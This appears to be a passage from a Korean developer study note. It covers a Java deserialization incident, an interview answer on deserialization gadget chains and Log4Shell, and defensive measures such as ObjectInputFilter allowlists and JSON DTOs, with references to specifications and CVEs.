> **증상**: 사내 관리 서버에서 알 수 없는 프로세스가 돌고 있었어요. 관리 서버는 바깥에 열려 있지 않았어요.
> **원인**: 관리 서버는 공유 캐시에서 "최근 주문 목록"을 자바 직렬화 바이트로 꺼내 `readObject`로 읽었어요. 그 캐시에는 바깥에 열린 다른 서비스도 쓸 수 있었고, 그 서비스의 취약점으로 공격자가 캐시 값을 덮어썼어요. 관리 서버의 클래스 경로에는 오래된 컬렉션 라이브러리가 남아 있었고, 조작된 바이트가 그 라이브러리 클래스들을 이어 명령을 실행했어요. "캐시는 내부 데이터"라는 가정이 깨진 거예요.
> **해결**: 캐시 값을 JSON(명시적 DTO, 다형성 타입 기능 끔)으로 바꾸고, 전환 기간 동안 `jdk.serialFilter` 허용 목록을 걸었어요. 오래된 라이브러리를 정리하고 캐시 접근 권한을 서비스별로 나눴어요. 침해된 서버는 재구축하고 비밀을 모두 교체했어요.
> **교훈**: "내부에서 온 데이터"도 그 저장소에 쓸 수 있는 가장 약한 서비스만큼만 믿을 수 있어요. 역직렬화의 입력은 언제나 바깥 데이터로 보세요.

### 🎤 면접 포인트

> [!question]- Q. 자바 역직렬화 취약점은 왜 생기고 어떻게 막나요? Log4Shell과는 어떤 관계가 있나요?
> **답변 뼈대**: 자바 직렬화는 바이트 안에 생성할 클래스 이름과 필드 값을 담기 때문에, ObjectInputStream으로 바깥 바이트를 읽으면 보낸 쪽이 클래스 경로의 Serializable 클래스를 골라 생성자 없이 만들 수 있습니다. 그 과정에서 readObject 같은 훅과 컬렉션의 hashCode, compareTo가 호출되는데, 여러 라이브러리의 이런 메서드를 필드 값으로 이어 붙인 가젯 체인이 원격 코드 실행으로 이어졌습니다. 형 변환이나 instanceof 검사는 객체가 다 만들어진 뒤라 소용이 없습니다. 그래서 믿을 수 없는 데이터에는 자바 직렬화 대신 JSON 같은 형식을 쓰고, 꼭 써야 하면 ObjectInputFilter로 허용 목록과 나머지 거부, 깊이와 배열 크기 한도를 걸며, JVM 전체 필터와 JDK 17의 필터 팩토리를 활용합니다. 데이터 타입은 정식 생성자로 검증되는 레코드가 더 안전합니다. Log4Shell은 Log4j 2가 완성된 로그 메시지에 ${} 치환을 적용해 사용자 입력 속 jndi 조회가 원격 서버로 가고, 그 응답이 원격 클래스 로딩이나 역직렬화 가젯으로 이어진 사건입니다. 둘 다 바깥 데이터가 프로그램의 행동을 고르게 한 문제이고, 업데이트, SBOM, 나가는 연결 차단, 침해 조사와 비밀 교체를 함께 해야 합니다.
> **꼬리 질문** → "필터를 허용 목록으로 만들면 완전히 안전한가요?" → 허용한 클래스 자체에 위험한 훅이 없어야 하고, 필터는 만나는 순서대로 확인하므로 허용된 클래스는 이미 만들어집니다. 그래서 허용 목록은 단순한 데이터 클래스나 레코드로 좁히고, 깊이·크기 한도를 함께 겁니다.

### 🔗 근거

- 실행 확인(JDK 25.0.4.1): `DeserLab.java`(① 직렬화 바이트 속 클래스 이름, 훅 → `ClassCastException` 순서, 역직렬화 때 생성자 미호출, ② 바이트 1개 수정 시 클래스 `Range[9..5]` vs 레코드 `InvalidObjectException`, ③ 패턴 필터 허용·거부, 필터 질문, 깊이·배열 한도, `-Djdk.serialFilter` 자식 JVM, ④ 메시지 치환 로거 vs 고친 로거; 세 번 실행 모두 같음), 퀴즈 2(기본 세 번 + Serial·Parallel·ZGC·`-Xint` 동일)
- Java Object Serialization Specification, `ObjectInputFilter`·`ObjectInputStream` API 문서, JEP 290, JEP 415, JEP 395(레코드)
- Apache Log4j Security Vulnerabilities(CVE-2021-44228·45046·45105·44832, 영향·수정 버전), JDK-8290367(`trustSerialData` 기본값 변경, 17.0.13·11.0.25·8u432 백포트), Oracle JDK 8u191 릴리스 노트(`trustURLCodebase`)
- Frohoff & Lawrence, "Marshalling Pickles"(AppSecCali 2015), OWASP Deserialization Cheat Sheet, CWE-502
